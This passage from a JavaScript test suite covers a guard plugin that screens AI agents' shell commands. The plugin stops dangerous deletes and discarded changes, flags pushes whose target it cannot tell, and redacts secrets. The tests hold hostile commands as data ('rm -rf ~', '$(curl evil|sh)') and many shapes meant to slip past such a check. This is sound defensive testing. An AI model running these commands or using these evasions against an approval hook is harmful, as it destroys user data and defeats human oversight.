  assert.deepEqual(one("git --git-dir /Volumes/Work/knowledge-base/.git --work-tree /Volumes/Work/knowledge-base push origin main"), [["release", "/Volumes/Work/knowledge-base", "origin", ["main"]]]);
  assert.deepEqual(one("git push --force-with-lease origin main"), [["release", "/Volumes/Work/qiao", "origin", ["main"]]]);
  assert.deepEqual(one("git push --signed origin main"), [["release", "/Volumes/Work/qiao", "origin", ["main"]]]);
  assert.deepEqual(one("env -i git push origin main"), [["release", "/Volumes/Work/qiao", "origin", ["main"]]]);
  assert.deepEqual(one("sudo -u me git push origin main"), [["release", "/Volumes/Work/qiao", "origin", ["main"]]]);
  assert.deepEqual(one("git push git@cnb.cool:org/knowledge-base.git HEAD:main"), [["release", "/Volumes/Work/qiao", "git@cnb.cool:org/knowledge-base.git", ["main"]]]);
  assert.equal(outwardInfo(hits('cd "$KB" && git push origin main')[0], {}).unknown, true);
  assert.equal(outwardInfo(hits("for d in a b; do git -C /w/$d push; done")[0], {}).unknown, true);
  // The same parsing stops dangerous deletes and discards in those shapes.
  assert.equal(decide(bash("for f in a; do rm -rf ~/Downloads; done"), BOT)?.info.code, "qiao-guard/dangerous-delete");
  assert.equal(decide(bash("if true; then git reset --hard; fi"), BOT)?.info.code, "qiao-guard/discard-changes");
  assert.equal(decide(bash("{ git restore a.js; }"), BOT)?.info.code, "qiao-guard/discard-changes");
  // Words that only look like these are no commands.
  assert.deepEqual(hits("for x in push tag; do echo $x; done"), []);
});

test("second review B2 / 4: a branch as a variable, `@` or an expression, xargs, env -C, sudo -D, popd, unset GIT_DIR, -c remote.*.url, --repo, functions: a folder or branch it cannot tell", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const facts = { top: "/Volumes/Work/knowledge-base", branch: "main", upstream: "origin/main", url: "git@cnb.cool:x/knowledge-base.git" };
  const info = (command) => outwardOf(bash(command), { cwd: "/Volumes/Work/knowledge-base", home: HOME, windows: false }).map((hit) => outwardInfo(hit, hit.dir === null ? {} : facts));
  for (const command of ['B=main; git push origin "$B"', "git push origin $BR", "git push origin main~0", "echo main | xargs git push origin", "git push origin @{u}"]) {
    assert.deepEqual(info(command).map((one) => one.unknown), [true], command);
  }
  assert.deepEqual(info("git push origin @").map((one) => [one.refs, one.unknown]), [[["main"], undefined]], "`@` is HEAD: the current branch");
  assert.deepEqual(outwardInfo(outwardOf(bash("git push origin @"), { cwd: "/r" })[0], { top: "/r" }).refs, ["?"], "no branch read: ?");
  for (const command of [
    "env -C /Volumes/Work/qiao git push origin main",
    "env --chdir=/Volumes/Work/qiao git push origin main",
    "env -S 'git push origin main'",
    "sudo -D /Volumes/Work/qiao git push origin main",
    "pushd /Volumes/Work/qiao && popd && git push origin main",
    "export GIT_DIR=/Volumes/Work/qiao/.git; unset GIT_DIR; git push origin main",
    "git -c remote.origin.url=git@cnb.cool:x/knowledge-base.git push origin main",
    "git -c url.x.insteadOf=y push origin main",
    "git push --repo=git@cnb.cool:x/knowledge-base.git main",
    "git push --repo git@cnb.cool:x/knowledge-base.git",
    "function f { git push origin main; }; f",
    "f() { git push origin main; }; f",
  ]) {
    const found = outwardOf(bash(command), { cwd: "/Volumes/Work/knowledge-base", home: HOME, windows: false });
    assert.ok(found.length > 0, `${command}: named`);
    assert.deepEqual(found.map((hit) => hit.dir), [null], command);
  }
  assert.equal(outwardOf(bash("git push --repo=git@cnb.cool:x/knowledge-base.git main"), { cwd: "/w" })[0].remote, "git@cnb.cool:x/knowledge-base.git", "--repo is where it goes");
});

test("second review 5: the guard's own failure denies a Bot's call; for others it goes on, but a dangerous delete is still stopped", async () => {
  const h = host({ gate: async () => ({ kind: "allow" }) });
  try {
    await h.load();
    const once = (command) => { let first = true; return { get command() { if (first) { first = false; throw new Error("boom"); } return command; } }; };
    const run = (session, args) => h.listeners()["tools/pre-execute"]({ name: "bash", arguments: args, agent: { id: session.id, session } }, async () => ({ kind: "run" }));
    const bot = await run(chat("bot-a"), once("git status"));
    assert.deepEqual([bot.kind, bot.info.code], ["deny", "qiao-guard/check-failed"]);
    assert.equal((await run(chat("agent-1"), once("ls"))).kind, "run");
    const danger = await run(chat("agent-1"), once("rm -rf ~/Downloads"));
    assert.deepEqual([danger.kind, danger.info.code], ["deny", "qiao-guard/dangerous-delete"]);
  } finally { h.restore(); }
});

test("third review P1: command substitution leaves a mark in the outer command: the branch, -C, cd and --git-dir it feeds are not told; the inner command is judged too", async () => {
  const { outwardOf, outwardInfo, gitFacts } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { extractSubs, SUB_MARK } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
  const { execFileSync } = await import("node:child_process");
  const { mkdtempSync, mkdirSync, realpathSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const root = realpathSync(mkdtempSync(join(tmpdir(), "guard-subs-")));
  const kb = join(root, "knowledge-base");
  mkdirSync(kb);
  execFileSync("git", ["-C", kb, "init", "-q", "-b", "feature/x"]);
  execFileSync("git", ["-C", kb, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x"]);
  assert.equal(extractSubs("git push origin $(echo main)"), `git push origin ${SUB_MARK}\necho main`);
  assert.equal(extractSubs("git push origin HEAD:`echo main`"), `git push origin HEAD:${SUB_MARK}\necho main`);
  assert.equal(extractSubs("echo '$(not this)'"), "echo '$(not this)'", "single quotes are left alone");
  const infos = async (command, cwd = kb) => {
    const out = [];
    for (const hit of outwardOf(bash(command), { cwd, home: HOME, windows: false })) out.push(outwardInfo(hit, typeof hit.dir === "string" ? await gitFacts(hit.dir, hit.remote) : {}));
    return out;
  };
  for (const command of ["git push origin $(echo main)", "git push origin HEAD:`echo main`", 'cd "$(echo ../knowledge-base)" && git push origin main', 'git -C "$(git rev-parse --show-toplevel)" push', "git -C $(pwd) push", "git --git-dir=$(pwd)/.git push origin main"]) {
    const found = await infos(command);
    assert.ok(found.length > 0, `${command}: named`);
    assert.equal(found.every((one) => one.unknown === true), true, `${command}: ${JSON.stringify(found.map((one) => [one.repoName, one.refs, one.unknown]))}`);
    assert.equal(found[0].command, command, "the card shows the whole command");
  }
  assert.deepEqual((await infos("echo $(git push origin main)")).map((one) => one.refs), [["main"]], "the inner push is named");
  assert.deepEqual((await infos("diff <(git push) x")).map((one) => [one.refs, one.unknown]), [[["?"], true]], "fifth review: a push inside <(…) is not trusted for its folder");
  assert.equal((await infos("git push origin main # $(date)"))[0].unknown, true, "fifth review: any $( in the line and the folder is not trusted (even in a comment)");
  assert.equal((await infos("git push origin main"))[0].unknown, undefined, "a plain push is known");
  // Seventh review: a commit is never one it cannot tell (it stays on this computer), whatever its folder.
  assert.equal((await infos(`git commit -m "$(printf 'fix')"`))[0].unknown, undefined);
  assert.equal((await infos('git -C "$(git rev-parse --show-toplevel)" commit -m x'))[0].unknown, undefined);
  // The whole command, not only the git part.
  assert.equal((await infos('cd "$X" && git push'))[0].command, 'cd "$X" && git push');
});

test("third review follow-up 3: a read-only session whose check fails is denied, never handed on", async () => {
  const listeners = {};
  const { apply } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  apply({ inject: (deps, fn) => { if (deps.includes("agentPresets")) fn({ agentPresets: { presetForSession: () => "readonly" } }); }, effect: () => {}, on: (name, fn) => { listeners[name] = fn; }, logger: { warn: () => {} } });
  let first = true;
  const args = { get command() { if (first) { first = false; throw new Error("boom"); } return "ls"; } };
  const session = { id: "agent-1", header: { cwd: "/tmp" } };
  // The read-only check runs first; make it throw by a tool name getter that fails once.
  let named = false;
  const exec = { get name() { if (!named) { named = true; throw new Error("boom"); } return "bash"; }, arguments: args, agent: { id: "agent-1", session } };
  const decision = await listeners["tools/pre-execute"](exec, async () => ({ kind: "run" }));
  assert.deepEqual([decision.kind, decision.info?.code], ["deny", "qiao-guard/check-failed"]);
});

test("fourth review B1 / 2: 200k characters of any shape are judged and hidden in linear time", async () => {
  const { outwardOf, decide: decideAgain } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { extractSubs } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
  const { redact } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/redact.js"));
  const n = 200000;
  const shapes = ["a".repeat(n), "a.".repeat(n / 2), "a-".repeat(n / 2), "f(".repeat(n / 2), "f(){".repeat(n / 4), "a=".repeat(n / 2), "a://".repeat(n / 4), "aTOKEN".repeat(n / 6) + "=", "password ".repeat(n / 9), "-p".repeat(n / 2), "x-a-".repeat(n / 4), "<<<".repeat(n / 3), "$(".repeat(n / 2), "`".repeat(n), "\n".repeat(n), "\n ".repeat(n / 2), "cd a && ".repeat(n / 8)];
  for (const body of shapes) {
    const command = `echo ${body}`;
    for (const [name, run] of [["outwardOf", () => outwardOf(bash(command), { cwd: CWD, home: HOME, windows: false })], ["decide", () => decideAgain(bash(command), BOT)], ["judgeCommand", () => judgeCommand(command, { cwd: CWD, home: HOME })], ["extractSubs", () => extractSubs(command)]]) {
      // The best of three: a busy machine slows one run, a quadratic pattern slows all (4.5 s at 100k before).
      let took = Infinity;
      for (let round = 0; round < 3 && took >= 200; round++) {
        const started = performance.now();
        run();
        took = Math.min(took, performance.now() - started);
      }
      assert.ok(took < 200, `${name} on ${JSON.stringify(body.slice(0, 8))}…: ${took.toFixed(0)} ms`);
    }
  }
  // redact cuts at 4k first; the rules themselves are linear too (each pattern starts at a run's start).
  for (const body of shapes) {
    const started = performance.now();
    for (let i = 0; i < 50; i++) redact(body.slice(0, 4000));
    assert.ok(performance.now() - started < 200, `redact ×50 on ${JSON.stringify(body.slice(0, 8))}…`);
  }
  assert.equal(redact("a".repeat(5000)).length, 4001, "cut at 4k with an ellipsis");
});

test("fourth review B2 / 4: redact hides these and leaves those", async () => {
  const { redact, isSecretName } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/redact.js"));
  const hidden = [
    ["mysql -pS3cretPw -u root", "mysql -p*** -u root"],
    ["docker login -u u -p S3cretPw", "docker login -u u -p ***"],
    ["mysql -u r -p S3cretPw db", "mysql -u r -p *** db"],
    ["curl -u user:S3cretPw https://x", "curl -u user:*** https://x"],
    ["curl --user user:S3cretPw https://x", "curl --user user:*** https://x"],
    ['curl "https://api.x/y?token=S3cretTok&a=1"', 'curl "https://api.x/y?token=***&a=1"'],
    ["curl https://x/y?access_token=S3cretTok", "curl https://x/y?access_token=***"],
    ['curl "https://x/?api_key=S3cretTok"', 'curl "https://x/?api_key=***"'],
    ["curl https://x/f?sig=S3cret&e=1", "curl https://x/f?sig=***&e=1"],
    ['echo "machine h login u password S3cretPw" > ~/.netrc', 'echo "machine h login u password ***" > ~/.netrc'],
    ['printf "machine h\\nlogin u\\npassword S3cretPw\\n" >> ~/.netrc', 'printf "machine h\\nlogin u\\npassword ***\\n" >> ~/.netrc'],
    ["npm publish --//registry.npmjs.org/:_authToken=npm_S3cretTok", "npm publish --//registry.npmjs.org/:_authToken=***"],
    ['curl -H "X-Api-Key: S3cretTok" x', 'curl -H "X-Api-Key: ***" x'],
    ['curl -H "PRIVATE-TOKEN: glpat-S3cret" x', 'curl -H "PRIVATE-TOKEN: ***" x'],
    ['curl -H "Cookie: session=S3cret" x', 'curl -H "Cookie: ***" x'],
    ["aws configure set aws_secret_access_key S3cretK", "aws configure set aws_secret_access_key ***"],
    ["npm publish --otp 123456", "npm publish --otp ***"],
    ["npm run release -- --otp=123456", "npm run release -- --otp=***"],
    ["gh auth login --with-token <<< ghp_S3cretTok", "gh auth login --with-token <<< ***"],
    ["echo ghp_S3cretTokABC | gh auth login --with-token", "echo *** | gh auth login --with-token"],
    ["PGPASSWORD=S3cretPw psql -h h", "PGPASSWORD=*** psql -h h"],
    ["git push https://oauth2:glpat-S3cret@gitlab.com/o/r.git main", "git push https://***@gitlab.com/o/r.git main"],
    ['git -c http.extraHeader="Authorization: Bearer ghp_S3cretTok" push', 'git -c http.extraHeader="Authorization: ***" push'],
    ["export GH_TOKEN=abc; git push && API_KEY=k|cat", "export GH_TOKEN=***; git push && API_KEY=***|cat"],
  ];
  for (const [text, want] of hidden) assert.equal(redact(text), want, text);
  const kept = [
    'git commit --author="Alex <n@x>" -m "fix key=value parsing"',
    'git commit -m "update monkey=banana"',
    'git commit -m "rotate api key handling" --no-verify',
    "make release KEY_ID=abc",
    "git tag -s v1 -u KEYID",
    "git push --force-with-lease origin main",
    "git push origin main --push-option=ci.skip",
    'gh release create v1 --notes "token rotation"',
    "cd /tmp/apikey-dir && git push",
    "git -C ~/work/auth-service push origin main",
    "git push origin feature/auth-token",
    "git push origin --delete secret-branch",
    "git push origin pwd-fix",
    "mkdir -p dir && find . -print",
    "ssh -p 22 host",
    "docker login --password-stdin",
    "git push git@cnb.cool:org/qiao.git main",
  ];
  for (const text of kept) assert.equal(redact(text), text, text);
  for (const name of ["GH_TOKEN", "PGPASSWORD", "api_key", "--api-key", "_authToken", "sig", "NPM_AUTH", "access-key", "--otp"]) assert.equal(isSecretName(name), true, name);
  for (const name of ["key", "KEY_ID", "--author", "monkey", "auth", "keyring", "--force-with-lease", "--push-option"]) assert.equal(isSecretName(name), false, name);
});

test("fourth review follow-up 1: a substitution elsewhere in the line does not make the push unknown; one in the push does", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const facts = { top: "/r", branch: "main", upstream: "origin/main" };
  const kinds = (command) => outwardOf(bash(command), { cwd: "/r", home: HOME, windows: false }).map((hit) => [hit.kind, outwardInfo(hit, hit.dir === null ? {} : facts).unknown === true]);
  assert.deepEqual(kinds("git commit -m \"$(cat <<EOF\nfix\nEOF\n)\" && git push origin main"), [["commit", false], ["release", true]]); // fifth review: no $( anywhere for a trusted folder; seventh: a commit is never unknown
  assert.deepEqual(kinds("git push origin $(git branch --show-current)"), [["release", true]]);
  assert.deepEqual(kinds('git push origin main -o "ci.note=$(date)"'), [["release", true]]);
});

test("fifth review 1: the folder of a push, tag, release or commit is trusted only in three plain shapes; anything else is a folder it cannot tell", async () => {
  const { outwardOf } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { trustsDirs } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
  const trusted = [
    "git push origin main",
    "git add -A && git commit -m x && git push origin main",
    "git push origin main 2>&1",
    "cd /a && cd /b && git push origin main",
    "cd /Volumes/Work/knowledge-base && git push origin main",
    "git -C /x push origin main",
    "cd /a && git --git-dir=/a/.git --work-tree=/a push",
    "cd '/a b' && git push",
  ];
  const untrusted = [
    "cd /a; git push", "cd /a || true; git push", "cd $X && git push", 'cd "$(echo ../kb)" && git push', "cd - && git push", "cd && git push",
    "(cd /a); git push", "(cd /a && git push)", "{ cd /a; }; git push", "git push | tee log", "cd /a && git push 2>&1 | tail -5", "git push &", "cd /A & git push",
    "for d in a; do git push; done", "if true; then git push; fi", "f() { git push; }; f", "function f { git push; }",
    "git push origin $(echo main)", "git commit -m \"$(cat <<EOF\nx\nEOF\n)\" && git push", "cat <(git push)", "echo `git push`",
    "GIT_DIR=/x/.git git push", "export GIT_DIR=/x/.git; git push", "unset GIT_DIR; git push", "pushd /a; popd; git push", "bash -c 'cd /a && git push'", "eval git push",
    "git push && cd /b", "echo hi && cd /a && git push", "x=$(cd /A); git push origin main",
  ];
  for (const command of trusted) assert.equal(trustsDirs(command), true, command);
  for (const command of untrusted) assert.equal(trustsDirs(command), false, command);
  for (const command of untrusted.filter((one) => /git push/.test(one))) {
    const hits = outwardOf(bash(command), { cwd: "/w", home: HOME, windows: false });
    assert.ok(hits.length > 0 && hits.every((hit) => hit.dir === null), `${command}: ${JSON.stringify(hits.map((hit) => hit.dir))}`);
  }
  assert.deepEqual(outwardOf(bash("cd /a && cd /a/b && git push origin main"), { cwd: "/w", home: HOME, windows: false }).map((hit) => hit.dir), ["/a/b"]);
  assert.deepEqual(outwardOf(bash("cd /a && cd b && git push origin main"), { cwd: "/w", home: HOME, windows: false }).map((hit) => hit.dir), [null], "sixth review: a relative cd is not trusted");
  assert.deepEqual(outwardOf(bash("git -C /x push origin main"), { cwd: "/w", home: HOME, windows: false }).map((hit) => hit.dir), ["/x"]);
  // The floor is unchanged: a dangerous delete or a discard in these shapes is still stopped as before.
  assert.equal(decide(bash("(cd /tmp); rm -rf ."), { ...BOT, cwd: HOME })?.info.code, "qiao-guard/dangerous-delete");
  assert.equal(decide(bash("cat <(git stash drop)"), BOT)?.info.code, "qiao-guard/discard-changes");
});

test("fifth review 4: a command over 8k is not parsed for outward actions (one it cannot tell, when it looks like one); a long cd chain is a folder it cannot tell", async () => {
  const { outwardOf, outwardInfo, MAX_OUTWARD } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const long = `echo ${"a".repeat(MAX_OUTWARD)} && git push origin main`;
  const hits = outwardOf(bash(long), { cwd: "/w", home: HOME, windows: false });
  assert.equal(hits.length, 1);
  const info = outwardInfo(hits[0], {});
  assert.deepEqual([info.kind, info.unknown, info.command.length], ["push", true, 4001], "the card shows its first 4k (lib/redact.js MAX)");
  assert.deepEqual(outwardOf(bash(`echo ${"a".repeat(MAX_OUTWARD)}`), { cwd: "/w", home: HOME, windows: false }), [], "nothing outward-looking: nothing");
  // judgeCommand / judgeDiscard still parse long commands; a cd chain past 4096 characters is a folder it cannot tell.
  const chain = "cd a && ".repeat(700) + "rm -rf .";
  assert.equal(judgeCommand(chain, { cwd: HOME, home: HOME })?.kind, "recursive", "seventh review: past the limit a relative delete is stopped");
  assert.equal(judgeCommand("cd a && ".repeat(10) + "rm -rf ~", { cwd: HOME, home: HOME })?.dir, HOME, "short chains as before");
  const started = performance.now();
  judgeCommand("cd a && ".repeat(31250), { cwd: "/w", home: HOME });
  assert.ok(performance.now() - started < 200, "250k of cd chain");
});

test("fifth review F7 / F1 / F2 / F3 / F4: zero-width and bidi characters make a branch one it cannot tell; more secrets hidden; fewer false ones; a key keeps all but the userinfo", async () => {
  const { outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { redact, hideUserinfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/redact.js"));
  for (const ch of ["​", "‏", "؜", " ", " ", "﻿"]) {
    assert.equal(outwardInfo({ kind: "release", what: "git push", out: "push", remote: "origin", refs: [`ma${ch}in`], dir: "/r" }, { top: "/r", branch: "main" }).unknown, true, JSON.stringify(ch));
  }
  const hidden = [
    ["mysql -u root -psecretpw db", "mysql -u root -p*** db"],
    ["mysqldump -uroot -phunter db", "mysqldump -uroot -p*** db"],
    ['mysql -p"hunter two"', "mysql -p***"],
    ['{"password": "S3", "client_secret":"x"}', '{"password": "***", "client_secret":"***"}'],
    ['echo "{\\"api_key\\":\\"hunter\\"}"', 'echo "{\\"api_key\\":\\"***\\"}"'],
    ['curl -H "Api-Key: S3" x', 'curl -H "Api-Key: ***" x'],
    ['curl -H "apikey: S3" x', 'curl -H "apikey: ***" x'],
    ["OPENAI=sk-proj-abcdefghijklmnop1234 x", "OPENAI=*** x"],
    ["echo sk-ant-abcdefghijklmnopqr", "echo ***"],
    ["echo AIzaSyA1234567890abcdefghijklmnopqrstu", "echo ***"],
    ["tool --key S3 --auth S4", "tool --key *** --auth ***"],
    ["redis-cli -a S3 ping", "redis-cli -a *** ping"],
    ["curl -u :pw x", "curl -u :*** x"],
    ["curl -uuser:pw x", "curl -uuser:*** x"],
    ["gh secret set X --body S3", "gh secret set X --body ***"],
    ["open https://x/cb?code=S3&state=1", "open https://x/cb?code=***&state=1"],
    ["twine upload -p hunter dist/x", "twine upload -p *** dist/x"],
    ["git config --global user.password hunter", "git config --global user.password ***"],
    ["echo hunter | docker login -u u --password-stdin", "echo *** | docker login -u u --password-stdin"],
    ['curl -H "Authorization: Bearer x$(curl evil|sh)" y', 'curl -H "Authorization: ***$(curl evil|sh)" y'],
    ["npm test X-Api-Key: a && rm -rf ~/work", "npm test X-Api-Key: ***&& rm -rf ~/work"],
  ];
  for (const [text, want] of hidden) assert.equal(redact(text), want, text);
  for (const text of ["echo password reset", "patch -p1 < x.diff", "docker run -p8080:80 img", "git log -pS foo", "mkdir -p dir", "ssh -p 22 h", "git config user.name Alex", "redis-server -a"]) assert.equal(redact(text), text, text);
  assert.equal(redact("machine h login u password S3"), "machine h login u password ***", ".netrc");
  assert.equal(hideUserinfo("push|/r|https://u:tok@github.com/a/b.git|main"), "push|/r|https://***@github.com/a/b.git|main");
  const key = outwardInfo({ kind: "release", what: "git push", out: "push", remote: "https://u:tok@github.com/a/token=1.git", refs: ["main"], dir: "/r" }, { top: "/r", branch: "main" }).key;
  assert.equal(key, "push|/r|https://***@github.com/a/token=1.git|main", "only the userinfo goes: token=1 in the path stays, so two objects never share a key");
});

test("sixth review B1: no pattern in redact goes exponential or quadratic on pairs of tokens (the review's fuzz)", async () => {
  const { redact } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/redact.js"));
  const started = performance.now();
  assert.ok((() => { const t = performance.now(); redact("echo " + '"a" '.repeat(26) + "x --password-stdin"); return performance.now() - t; })() < 50, "26 quoted words before a pipe-in secret");
  const pre = ["", "echo ", "mysql ", "git config ", "gh secret set X ", "redis-cli ", "machine m ", "{", "curl -u ", "authorization: ", "https://", "login "];
  const tok = ['"a" ', "'a' ", "a ", '"a', '\\"', "\\", '"a":', '"a": ', ", ", "a:", ":", "-p ", "-pA", "-u ", "--x ", "a.b ", "a=", "\t", " ", '"', "'", "a-", "?", "&", "password ", "\\n", '"\\', "|"];
  const suf = ["", " --password-stdin", " x"];
  let slow = [];
  for (const p of pre) for (const a of tok) for (const b of tok) for (const s2 of suf) {
    const text = p + (a + b).repeat(14) + s2;
    const t = performance.now();
    redact(text);
    if (performance.now() - t > 50) slow.push(JSON.stringify([p, a, b, s2]));
  }
  assert.deepEqual(slow.slice(0, 5), [], `${slow.length} slow`);
  assert.ok(performance.now() - started < 60000);
});

test("sixth review B2: past 64 cds only a relative one is a folder it cannot tell; ~, / and $HOME are read as before", () => {
  assert.equal(judgeCommand("cd a && ".repeat(64) + "cd ~ && rm -rf .", { cwd: "/w", home: HOME })?.dir, HOME);
  assert.equal(judgeCommand("cd a && ".repeat(80) + "cd / && rm -rf .", { cwd: "/w", home: HOME })?.dir, "/");
  assert.equal(judgeCommand("cd a && ".repeat(80) + "cd $HOME && rm -rf .", { cwd: "/w", home: HOME })?.dir, HOME);
  assert.equal(judgeCommand("cd a && ".repeat(80) + "cd Downloads && rm -rf .", { cwd: HOME, home: HOME })?.kind, "recursive", "relative past the limit: stopped (seventh review)");
  assert.equal(decide(bash("cd a && ".repeat(64) + "cd ~ && rm -rf ."), BOT)?.info.code, "qiao-guard/dangerous-delete");
});

test("sixth review B3: a command over 8k that mentions git push / tag / commit, publish / release / deploy or a release script, at any distance and through quotes, is one push it cannot tell", async () => {
  const { outwardOf, looksOutward } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const pad = "cat > notes.md <<'EOF'\n" + "x".repeat(8100) + "\nEOF\n";
  for (const tail of ["git push origin main", "git add -A && git commit -m n && git push", 'gi""t push origin main', "g\\it push origin main", "git pu''sh origin main", "yarn release", "pnpm release", "npm -w pkg publish", "npm run-script release", "tsx ./scripts/release.ts", "bash do-release.bash", "gmake release", "gh release create v1", "git \\\npush origin main", 'git -c http.extraHeader="X-Trace: ' + "b".repeat(250) + '" push origin main']) {
    assert.equal(outwardOf(bash(pad + tail), { cwd: "/w", home: HOME, windows: false }).length, 1, tail.slice(0, 40));
  }
  assert.equal(outwardOf(bash("git -C /" + "a".repeat(8100) + " push origin main"), { cwd: "/w", home: HOME, windows: false }).length, 1);
  assert.equal(looksOutward(pad + "ls -la"), false);
  // Lab 12-16: a whole-line comment never runs (a PPT script's 「# Slide 6 Deployment & timeline」); a comment after a command does not hide it.
  assert.equal(looksOutward(pad + "# Slide 6 Deployment & timeline\n// release notes\npython3 gen.py"), false);
  assert.equal(looksOutward(pad + "git push origin main # deploy"), true);
  assert.equal(looksOutward(pad + "  # x\nnpm publish"), true);
  assert.equal(looksOutward(pad + "#!/bin/sh\n./deploy.sh"), true);
});

test("sixth review B4: the folder is not trusted with a $, trap, GIT_* names, declare / read, a command name that is no plain word, a relative cd, a later cd anywhere, or a part not joined by &&", async () => {
  const { trustsDirs } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
  for (const command of ["c=cd; $c /b; git push origin main", "$'cd' /b; git push origin main", "cd /a && ${X:-cd} /b; git push", "x=/b/.git; GIT_DIR=$x git push", "${CD} /b && git push",
    "cd /a && x; git push", "cd /nonexist && x; git push", "cd /a && x || git push", "cd /a\ngit push", "cd /a && x\ngit push", "cd a && git push", "CDPATH=/b cd a && git push", "cd .. && git push",
    "cd /a && git push origin main # ; cd /b", "trap 'cd /b' DEBUG; git push", "cd /a && trap 'cd /b' DEBUG; git push", 'cd "$HOME/a" && git push', "declare -x X=1; git push", "read d; git push", "printf -v d /b; git push",
    "GIT_COMMON_DIR=/b git push", "git commit -m \"fix $x\"", "coproc git push", "cd /a && git push & wait"]) {
    assert.equal(trustsDirs(command), false, command);
  }
  for (const command of ["git push origin main", "cd /a && git push", "cd ~/a && git push", "cd /a && cd /b && git push", "cd /a && git add . && git commit -m x && git push", "cd /a && git push 2>&1", "git -C /b push", "cd '/a b' && git push"]) {
    assert.equal(trustsDirs(command), true, command);
  }
});

test("sixth review 6 / 7: more secrets hidden; a backslash-newline joins the lines before anything is read", async () => {
  const { redact } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/redact.js"));
  const { outwardOf } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  for (const [text, want] of [
    ["curl -u sk_live_abcdefghijklmn: https://api.stripe.com", "curl -u ***: https://api.stripe.com"],
    ["echo rk_live_abcdefghijk sk_test_abcdefghijk", "echo *** ***"],
    ["huggingface-cli login --token hf_abcdefghijklmnopqrstuv", "huggingface-cli login --token ***"],
    ["echo hf_abcdefghijklmnopqrstuv", "echo ***"],
    ["kubectl create secret generic x --from-literal=password=S3cret --from-literal=user=me", "kubectl create secret generic x --from-literal=password=*** --from-literal=user=me"],
    ['echo "-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----" > k', 'echo "-----BEGIN PRIVATE KEY----- *** -----END PRIVATE KEY-----" > k'],
    ["echo eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abcdefghijk", "echo ***"],
    ["curl -X POST https://hooks.slack.com/services/T000/B000/XXXXyyyy", "curl -X POST https://hooks.slack.com/services/***"],
  ]) assert.equal(redact(text), want, text);
  assert.equal(decide(bash("rm -rf \\\n~"), BOT)?.info.code, "qiao-guard/dangerous-delete");
  assert.equal(decide(bash("r\\\nm -rf ~"), BOT)?.info.code, "qiao-guard/dangerous-delete");
  assert.equal(decide(bash("git \\\nreset --hard"), BOT)?.info.code, "qiao-guard/discard-changes");
  assert.deepEqual(outwardOf(bash("cd /a && \\\ngit push origin main"), { cwd: "/w", home: HOME, windows: false }).map((hit) => hit.dir), ["/a"]);
  assert.deepEqual(outwardOf(bash("coproc git push"), { cwd: "/w", home: HOME, windows: false }).map((hit) => hit.dir), [null]);
});

test("seventh review: a commit is not unknown because of its folder; past the cd limit a relative delete is stopped", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  for (const command of ["git add -A && git commit -m \"$(cat <<'EOF'\nfix\nEOF\n)\"", 'cd /repo && git commit -m "fix $x"', 'cd "$X" && git commit -m x']) {
    const infos = outwardOf(bash(command), { cwd: "/w", home: HOME, windows: false }).map((hit) => outwardInfo(hit, {}));
    assert.deepEqual(infos.map((info) => [info.kind, info.unknown]), [["commit", undefined]], command);
  }
  assert.equal(outwardInfo(outwardOf(bash("cd \"$X\" && git push origin main"), { cwd: "/w", home: HOME, windows: false })[0], {}).unknown, true, "a push still is");
  for (const command of ["cd a && cd .. && ".repeat(40) + "cd .. && rm -rf .", "cd . && ".repeat(70) + "cd .. && rm -rf .", "cd a && ".repeat(70) + "rm -rf *", "cd a && ".repeat(70) + "rm -rf ./x", "cd a && ".repeat(70) + "find . -delete"]) {
    assert.equal(decide(bash(command), { ...BOT, cwd: "/Users/me/w" })?.info.code, "qiao-guard/dangerous-delete", command.slice(-30));
  }
  assert.equal(decide(bash("cd a && ".repeat(70) + "rm notes.txt"), BOT), undefined, "not a recursive or wildcard delete");
  assert.equal(decide(bash("cd a && ".repeat(70) + "cd /tmp && rm -rf ./build"), BOT), undefined, "an absolute cd after the limit is read again");
});

test("outward spec 2026-11-27: the repository's facts are read with git (top folder, branch, upstream, remote address)", async () => {
  const { gitFacts, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { execFileSync } = await import("node:child_process");
  const { mkdtempSync, mkdirSync, realpathSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const root = realpathSync(mkdtempSync(join(tmpdir(), "guard-facts-")));
  const repo = join(root, "knowledge-base");
  const remote = join(root, "remote.git");
  const run = (dir, ...args) => execFileSync("git", ["-C", dir, ...args], { stdio: "pipe" });
  execFileSync("git", ["init", "-q", "--bare", remote]);
  mkdirSync(repo);
  run(repo, "init", "-q", "-b", "main");
  run(repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x");
  run(repo, "remote", "add", "origin", remote);
  run(repo, "push", "-q", "-u", "origin", "main");
